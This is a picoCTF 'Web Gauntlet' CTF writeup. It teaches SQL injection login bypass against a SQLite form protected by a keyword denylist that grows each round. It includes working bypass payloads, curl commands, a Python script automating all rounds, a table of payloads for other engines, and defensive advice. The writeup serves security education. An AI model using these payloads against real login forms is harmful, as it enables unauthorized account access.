> [!NOTE]
> **CyLab Security Academy / picoCTF writeup.** Flags are redacted. Solve the live challenge for the real value. Only test applications you own or have permission to test.

## Know — Foundations and terminology

**Web Gauntlet** is a medium SQL injection challenge from picoCTF 2021. It has a login form and five rounds. Each round adds more forbidden SQL keywords or characters to a filter. You must log in as `admin` in every round. There is a `/filter.php` page that shows the current blocklist. The challenge teaches why keyword denylists fail: SQL has many synonyms, comment styles and operators, and a filter only blocks the exact strings someone remembered.

### Key terms

| Term | What it means in plain English |
| --- | --- |
| **SQL injection** | Putting SQL syntax into an input so the database runs it as part of the query. |
| **Authentication bypass** | Logging in without the real password by changing the query's logic. |
| **SQL comment** | Text that the database ignores. `--` starts a line comment; `/* ... */` is a block comment. |
| **String concatenation** | Joining strings, e.g. `'ad' \|\| 'min'` becomes `admin`. |
| **SQLite** | A small file-based SQL database. The `\|\|` operator concatenates strings. |
| **Denylist / blocklist** | Blocking specific words or characters. It is easy to miss variants. |
| **`/filter.php`** | The page that displays the current round's filter and the flag after you win. |

### Challenge summary

| Field | Value |
| --- | --- |
| Platform | CyLab Security Academy (picoCTF 2021 library) |
| Category | Web Exploitation |
| Difficulty | Medium |
| Bug class | SQL injection with evolving keyword denylists |
| Backend | SQLite |
| Tools | Browser, Burp Suite, `curl`, Python `requests` |
| Flag format | Redacted `picoCTF{...}` or `academy{...}` |

### How the rounds work

Every round uses the same login form and the same query shape, but the blocklist grows:

| Round | Newly blocked items | Useful idea |
| --- | --- | --- |
| 1 | `or` | End the query with a comment: `admin'--` |
| 2 | `or`, `and`, `like`, `=` | Use a block comment: `admin'/*` |
| 3 | `or`, `and`, `=`, `like`, `>`, `<` | The block comment still works |
| 4 | Adds `admin` | Split the word with concatenation: `ad'\|\|'min'/*` |
| 5 | Adds `union` | The same concatenation and comment still work |

The exact filter list can change slightly between challenge versions. Always read `/filter.php` in your own instance.

## Understand — How it works under the hood

The login handler builds a SQL query by string interpolation:

```php
$user = $_POST['user'];
$pass = $_POST['pass'];

$query = "SELECT username, password FROM users WHERE username='$user' AND password='$pass'";
$result = $db->query($query);
```

If the result returns a row for `admin`, you win the round. A normal login fails unless you know the password. With SQL injection you change the query so the `WHERE` condition is true for the admin row.

### Round 1: comment out the password check

When `or` is blocked, the simplest bypass does not need `or` at all. Put this in the username field:

```text
admin'--
```

The query becomes:

```sql
SELECT username, password FROM users
WHERE username='admin'--' AND password=''
```

`--` comments out the rest of the query, including the password check. The database returns the admin row. The password field can be empty.

### Round 2 and 3: block comments

Round 2 blocks `--` as well as `or`, `and`, `like` and `=`. SQLite also accepts C-style block comments `/* ... */`. Use:

```text
admin'/*
```

The query becomes:

```sql
SELECT username, password FROM users
WHERE username='admin'/*' AND password='' */
```

Everything after `/*` is ignored, so the password check disappears. Round 3 adds `>` and `<` but still does not block `/*`, so the same payload works.

### Round 4 and 5: hide the word `admin`

Round 4 blocks the literal string `admin`. The filter matches substrings, so typing `admin` anywhere fails. SQLite concatenates strings with `||`:

```sql
'ad' || 'min'  =  'admin'
```

Payload in the username field:

```text
ad'||'min'/*
```

The query becomes:

```sql
SELECT username, password FROM users
WHERE username='ad'||'min'/*' AND password='' */
```

SQLite evaluates the concatenation to `admin`, matches the admin row and ignores the rest. Round 5 adds `union` to the blocklist, but this payload never uses `union`, so it still works.

### Why denylists fail

A denylist tries to enumerate all dangerous syntax. SQL has:

- Multiple ways to write a comment: `--`, `/* */`, `#` in MySQL.
- Multiple ways to write string literals and concatenation: `'ad'||'min'`, `CONCAT()`, `CHAR()`, quoted identifiers.
- Many comparison synonyms: `=`, `LIKE`, `GLOB`, `IN`, `IS`, `BETWEEN`.
- Case variants: `Or`, `oR`, `OR`, comments inside keywords in some databases (`UN/**/ION`).
- Different whitespace: tabs, newlines, comments, parentheses.

A blocklist must cover every equivalent expression. Parameterised queries remove the problem at the root.

## Practice — Step-by-step walkthrough

> Use only the temporary challenge instance assigned to you. Each round runs against the same host and session.

### 1. Inspect the form and filter page

Open the challenge URL and read the page. It shows a login form and a link or mention of `/filter.php`. Open `/filter.php` first:

```bash
curl -s -c /tmp/gauntlet.jar http://<challenge-host>:<port>/filter.php
```

It shows the current blocklist. Round 1 usually says `or`. After each successful round, the filter changes and shows the next blocklist. After the last round, `/filter.php` contains the flag.

Inspect the form request in DevTools to get the field names. Typical names are `user` and `pass`.

### 2. Round 1

In the username field enter:

```text
admin'--
```

Leave the password empty or use any value. Submit. You should see a success message such as "Congrats, you logged in as admin". Visit `/filter.php` to confirm the filter changed to round 2.

### 3. Round 2 and round 3

For round 2, enter:

```text
admin'/*
```

Leave the password empty. Submit and check `/filter.php` for round 3. For round 3, use the same payload:

```text
admin'/*
```

### 4. Round 4 and round 5

For round 4, enter:

```text
ad'||'min'/*
```

For round 5, use the same payload again:

```text
ad'||'min'/*
```

The filter now blocks `union`, but the payload does not use `union`.

### 5. Read the flag

After round 5, visit `/filter.php` in the same browser session:

```bash
curl -s -b /tmp/gauntlet.jar http://<challenge-host>:<port>/filter.php | grep -oE '(picoCTF|academy)\{[^}]+\}'
```

The flag is shown in the filter page. It looks like `picoCTF{...redacted...}` or `academy{...redacted...}`. Keep the same session cookie across all rounds. If you lose it, start again from round 1.

### 6. Automate all five rounds with Python

```python
import requests

base = "http://<challenge-host>:<port>"
s = requests.Session()

rounds = [
    "admin'--",
    "admin'/*",
    "admin'/*",
    "ad'||'min'/*",
    "ad'||'min'/*",
]

for i, payload in enumerate(rounds, 1):
    r = s.post(f"{base}/index.php", data={"user": payload, "pass": ""})
    print(f"round {i}: {r.status_code} {len(r.text)} bytes")
    print(s.get(f"{base}/filter.php").text[:400])

print("FLAG PAGE:")
print(s.get(f"{base}/filter.php").text)
```

Adjust `/index.php` and the form field names to match the form. If the form uses GET or a different path, copy the request from DevTools and change only the payload.

### 7. Record the finding

- **Endpoint:** login form.
- **Vulnerability:** SQL injection through direct string interpolation.
- **Bypass progression:** comment out password, switch comment style, split blocked keyword with concatenation.
- **Fix:** use parameterised queries or prepared statements. Do not rely on keyword denylists.

## Master — Advanced edge cases, chaining and defense

### Useful SQLite login payloads

| Filter blocks | Payload idea | Why it works |
| --- | --- | --- |
| Nothing | `admin'--` | Comments out password check. |
| `--` | `admin'/*` | Block comment runs to the end. |
| `/*` and `--` | `ad'||'min' GLOB '*'` in one field | `GLOB` with wildcard matches any password; check field placement. |
| `or`, `and` | `admin'--` or `'||'` | Avoid boolean operators completely. |
| `admin` | `ad'||'min'` | Concatenation builds the string. |
| spaces | `admin'/**/--` or tabs/newlines | SQL accepts comments and whitespace characters. |

### Test SQL in a local SQLite shell

You can model the query and test payloads safely offline:

```bash
sqlite3 :memory: <<'SQL'
CREATE TABLE users (username TEXT, password TEXT);
INSERT INTO users VALUES ('admin', 'random-password');
SELECT username FROM users WHERE username='ad'||'min'/*' AND password='' */;
SQL
```

It returns the admin row. Modelling the query offline makes it easier to understand operator precedence and comment behaviour.

### Alternative routes in other database engines

- **MySQL:** `admin'#` comments out the rest. `' OR 1=1#` is a classic bypass.
- **PostgreSQL:** `admin'--` works, and `||` concatenates strings.
- **MSSQL:** `admin'--` works; stacked queries may be allowed.
- **SQLite:** `||` concatenates and `GLOB` is a SQLite-specific pattern operator that can bypass `LIKE` filters.
- **Oracle:** comment syntax and string concatenation differ; test locally before sending.

### Common mistakes

- **Using `--` with no trailing space in some databases.** SQLite treats `--` as a comment to end of line, but MySQL requires `-- ` with a space. In this challenge `admin'--` works in SQLite.
- **Not keeping the session cookie.** Each round follows the previous one in the same session.
- **Visiting `/filter.php` in a new browser or private window.** You lose the session and the round progress.
- **Adding `/*` without testing.** Some versions block `/*` in later rounds; read the current filter page.
- **Submitting the flag payload only once.** Each round requires a login submission.
- **Confusing filters on the username and password.** The filter applies to both fields; the payload lives in the username field here.

### Defense

- Use prepared statements with bound parameters. The query structure stays fixed and user input is data.
- Do not build SQL with string concatenation, even with "safe" escaping functions.
- Use an ORM correctly and avoid raw query fragments that take user input.
- Do not rely on keyword denylists. If you must add input validation, use an allowlist for usernames and strict length limits.
- Return generic login errors, not SQL errors or query details.
- Log failed logins and alert on repeated injection attempts.
- Use least-privilege database accounts so a successful injection cannot read or write unrelated tables.
